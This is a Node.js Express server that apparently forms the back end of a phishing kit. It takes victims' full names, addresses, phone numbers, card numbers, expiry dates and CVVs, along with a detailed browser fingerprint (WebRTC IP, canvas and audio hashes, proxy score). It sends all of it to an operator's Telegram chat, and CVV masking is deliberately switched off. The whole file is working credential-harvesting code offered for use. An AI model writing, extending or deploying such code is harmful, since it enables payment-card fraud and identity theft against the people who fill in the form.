/*
 * serve.js — single-page form relay to Telegram
 * Node 18+ (global fetch / FormData / Blob)
 *
 *   npm install
 *   TELEGRAM_BOT_TOKEN=123:ABC TELEGRAM_CHAT_ID=123456789 npm start
 *
 * Page:  /  -> single form (public/index.html)
 */
'use strict';

const path = require('path');
const express = require('express');

/* ------------------------------- config ------------------------------- */
const PORT      = process.env.PORT || 3000;
const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '';
const CHAT_ID   = process.env.TELEGRAM_CHAT_ID   || '';

const MASK_SENSITIVE = false;

if (!BOT_TOKEN || !CHAT_ID) {
  console.warn('[warn] TELEGRAM_BOT_TOKEN / TELEGRAM_CHAT_ID not set — submissions will fail.');
}

/* ------------------------- field definitions -------------------------- */
const IDENTITY_FIELDS = [
  { name: 'fullName', label: 'Full Name',         required: true },
  { name: 'phone',    label: 'Phone',             required: true },
  { name: 'address1', label: 'Address Line 1',    required: true },
  { name: 'address2', label: 'Address Line 2',    required: false },
  { name: 'city',     label: 'City',              required: true },
  { name: 'state',    label: 'State / Province',  required: true },
  { name: 'zipCode',  label: 'ZIP / Postal Code', required: true },
  { name: 'country',  label: 'Country',           required: true },
];

const CARD_FIELDS = [
  { name: 'cardName',         label: 'Cardholder Name',   required: true },
  { name: 'cardNumber',       label: 'Card Number',       required: true },
  { name: 'expiryMonth',      label: 'Expiry Month',      required: true },
  { name: 'expiryYear',       label: 'Expiry Year',       required: true },
  { name: 'cvv',              label: 'CVV',               required: true, mask: true },
  { name: 'csrf_token',       label: 'CSRF Token',        required: false },
  { name: 'timestamp',        label: 'Timestamp',         required: false },
  { name: 'userAgent',        label: 'User Agent',        required: false },
  { name: 'screenResolution', label: 'Screen Resolution', required: false },
];

/* ------------------------------- app ---------------------------------- */
const app = express();
app.disable('x-powered-by');
app.set('trust proxy', true);
app.use(express.json({ limit: '1mb' }));
app.use(express.urlencoded({ extended: true }));

/* --------------------------- Telegram helpers ------------------------- */
const apiUrl = (method) => `https://api.telegram.org/bot${BOT_TOKEN}/${method}`;

const esc = (s = '') =>
  String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');

async function tgCall(method, form) {
  const res  = await fetch(apiUrl(method), { method: 'POST', body: form });
  const data = await res.json().catch(() => ({}));
  if (!res.ok || !data.ok) {
    throw new Error(`Telegram ${method}: ${data.description || 'HTTP ' + res.status}`);
  }
  return data.result;
}

async function tgSendText(html) {
  const form = new FormData();
  form.append('chat_id', CHAT_ID);
  form.append('text', html.slice(0, 4096));
  form.append('parse_mode', 'HTML');
  form.append('disable_web_page_preview', 'true');
  return tgCall('sendMessage', form);
}

/* --------------------------- form plumbing ---------------------------- */
function wantsJson(req) {
  if (req.is('application/json')) return true;
  if (req.get('x-requested-with') === 'fetch') return true;
  return (req.get('accept') || '').includes('application/json');
}

function respond(req, res, status, payload) {
  if (wantsJson(req)) return res.status(status).json(payload);
  if (status >= 400) {
    return res.status(status).type('html')
      .send(`<pre style="font:14px/1.5 ui-monospace,monospace">${esc(payload.error)}</pre>`);
  }
  return res.redirect(payload.redirectTo || '/');
}

function bodySource(reqBody = {}) {
  if (reqBody && typeof reqBody.verificationData === 'object' && reqBody.verificationData !== null) {
    return reqBody.verificationData;
  }
  if (reqBody && typeof reqBody.fields === 'object' && reqBody.fields !== null) {
    return reqBody.fields;
  }
  return reqBody || {};
}

function readForm(source = {}, fields) {
  const values  = {};
  const missing = [];

  for (const f of fields) {
    let v = source[f.name];
    if (Array.isArray(v)) v = v[0];
    v = v == null ? '' : String(v).trim();
    values[f.name] = v.slice(0, 1000);
    if (f.required && !values[f.name]) missing.push(f.name);
  }
  return { values, missing };
}

function renderMessage(title, fields, values, req, extraLines = []) {
  const lines = [`<b>${esc(title)}</b>`, '━━━━━━━━━━━━━━━━━━'];

  for (const f of fields) {
    const raw = values[f.name];
    if (!raw) continue;
    const shown = f.mask && MASK_SENSITIVE ? '•'.repeat(Math.min(raw.length, 24)) : raw;
    lines.push(`<b>${esc(f.label)}:</b> <code>${esc(shown)}</code>`);
  }

  for (const line of extraLines) if (line) lines.push(line);

  lines.push('━━━━━━━━━━━━━━━━━━');
  lines.push(`🕒 ${new Date().toISOString()}`);
  const ip = req.ip || req.socket?.remoteAddress;
  if (ip) lines.push(`🌐 IP: <code>${esc(ip)}</code>`);

  return lines.join('\n');
}

function renderFingerprint(fp) {
  if (!fp || typeof fp !== 'object') return null;

  const tzOffset = Number(fp.tzOffset) || 0;
  const tzStr    = `${fp.timezone || 'unknown'} (UTC${tzOffset >= 0 ? '+' : ''}${tzOffset.toFixed(1)})`;
  const score    = Number(fp.proxyScore) || 0;
  const scoreEmoji = score >= 50 ? '🚨' : score >= 20 ? '⚠️' : '✅';

  const lines = [
    '🧬 Device Fingerprint',
    '━━━━━━━━━━━━━━━━━━━━',
    `🔑 Hash: ${fp.hash || 'unknown'}`,
  ];

  if (Array.isArray(fp.proxyReasons) && fp.proxyReasons.length) {
    lines.push(`${scoreEmoji} Proxy Score: ${score}/100`);
    lines.push(`   ↳ ${fp.proxyReasons.join(', ')}`);
  } else {
    lines.push(`${scoreEmoji} Proxy Score: ${score}/100`);
  }

  if (fp.webrtcPublicIP) {
    lines.push(`📡 WebRTC Public IP: ${fp.webrtcPublicIP}`);
    if (fp.mdns) lines.push('   ↳ mDNS obfuscation active');
  }
  if (fp.mdns) lines.push('🛡 Port scan protection active');

  if (fp.timezone)  lines.push(`🕐 Browser TZ: ${tzStr}`);
  if (fp.languages) lines.push(`🌍 Languages: ${fp.languages}`);
  if (fp.platform)  lines.push(`💻 Platform: ${fp.platform}`);
  if (fp.screen)    lines.push(`🖥 Screen: ${fp.screen}`);
  if (fp.hardware)  lines.push(`⚙️ Hardware: ${fp.hardware} cores`);
  if (fp.gpu)       lines.push(`🎮 GPU: ${fp.gpu}`);

  if (fp.canvasHash || fp.audioHash || fp.fontsHash) {
    lines.push('🧮 Signal Hashes:');
    if (fp.canvasHash) lines.push(`   canvas:${fp.canvasHash}`);
    if (fp.audioHash)  lines.push(`   audio:${fp.audioHash}`);
    if (fp.fontsHash)  lines.push(`   fonts:${fp.fontsHash} (${Number(fp.fontsCount) || 0})`);
  }

  if (fp.cameras != null || fp.microphones != null) {
    lines.push(`🎥 Media Devices: ${Number(fp.cameras) || 0} cam, ${Number(fp.microphones) || 0} mic`);
  }

  lines.push('━━━━━━━━━━━━━━━━━━━━');

  return '<pre>' + esc(lines.join('\n')) + '</pre>';
}

/* ------------------------------ page ---------------------------------- */
app.get('/', (req, res) =>
  res.sendFile(path.join(__dirname, 'public', 'index.html'))
);

/* --------------------------- Single submit ---------------------------- */
app.post('/api/submit', async (req, res, next) => {
  try {
    const src = bodySource(req.body);

    /* --- identity --- */
    const identityRaw = {
      fullName: String(src.fullName ?? '').trim(),
      phone:    String(src.phone    ?? '').trim(),
      address1: String(src.address1 ?? '').trim(),
      address2: String(src.address2 ?? '').trim(),
      city:     String(src.city     ?? '').trim(),
      state:    String(src.state    ?? '').trim(),
      zipCode:  String(src.zipCode  ?? '').trim(),
      country:  String(src.country  ?? '').trim(),
    };
    const identity = readForm(identityRaw, IDENTITY_FIELDS);

    /* --- card --- */
    const cardRaw = {
      cardName:         String(src.cardName ?? '').trim().slice(0, 200),
      cardNumber:       String(src.cardNumber ?? '').replace(/\s+/g, '').slice(0, 32),
      expiryMonth:      String(src.expiryMonth ?? '').trim().slice(0, 4),
      expiryYear:       String(src.expiryYear  ?? '').trim().slice(0, 4),
      cvv:              String(src.cvv ?? '').trim().slice(0, 6),
      csrf_token:       String(src.csrf_token ?? '').trim().slice(0, 200),
      timestamp:        String(src.timestamp || new Date().toISOString()).slice(0, 64),
      userAgent:        String(src.userAgent || req.get('user-agent') || '').slice(0, 500),
      screenResolution: String(src.screenResolution ?? '').trim().slice(0, 32),
    };
    const card = readForm(cardRaw, CARD_FIELDS);

    /* --- validate everything at once --- */
    const missing = [...identity.missing, ...card.missing];
    if (missing.length) {
      return respond(req, res, 400, {
        ok: false,
        error: `Missing required field(s): ${missing.join(', ')}`,
        missing,
      });
    }

    /* --- send identity --- */
    await tgSendText(renderMessage('🪪 Identity', IDENTITY_FIELDS, identity.values, req));

    /* --- send card --- */
    const extra = [];
    if (card.values.csrf_token)       extra.push(`<b>CSRF Token:</b> <code>${esc(card.values.csrf_token)}</code>`);
    if (card.values.screenResolution) extra.push(`<b>Screen:</b> <code>${esc(card.values.screenResolution)}</code>`);
    if (card.values.userAgent)        extra.push(`<b>Browser UA:</b> <code>${esc(card.values.userAgent)}</code>`);

    await tgSendText(renderMessage('💳 Card', CARD_FIELDS, card.values, req, extra));

    /* --- send fingerprint --- */
    if (req.body && req.body.fingerprint && typeof req.body.fingerprint === 'object') {
      const fpHtml = renderFingerprint(req.body.fingerprint);
      if (fpHtml) await tgSendText(fpHtml);
    }

    console.log(
      `[Submit] sent — ${identity.values.fullName} · ` +
      `****${card.values.cardNumber.slice(-4)}`
    );

    respond(req, res, 200, {
      ok: true,
      identityData: identity.values,
      cardData:     card.values,
    });
  } catch (err) {
    next(err);
  }
});

/* ------------------------------ misc ---------------------------------- */
app.get('/api/health', (req, res) => {
  res.json({
    ok: true,
    telegram: Boolean(BOT_TOKEN && CHAT_ID),
    time: new Date().toISOString(),
  });
});

app.use(express.static(path.join(__dirname, 'public'), { extensions: ['html'] }));

app.use((req, res) => {
  res.status(404).sendFile(path.join(__dirname, 'public', '404.html'), (err) => {
    if (err) res.status(404).type('txt').send('404 Not Found');
  });
});

app.use((err, req, res, _next) => {
  console.error('[error]', err);
  respond(req, res, 500, { ok: false, error: err.message || 'Server error' });
});

app.listen(PORT, () => {
  console.log(`✅ Server running on http://localhost:${PORT}`);
  console.log('   /  →  single form');
});
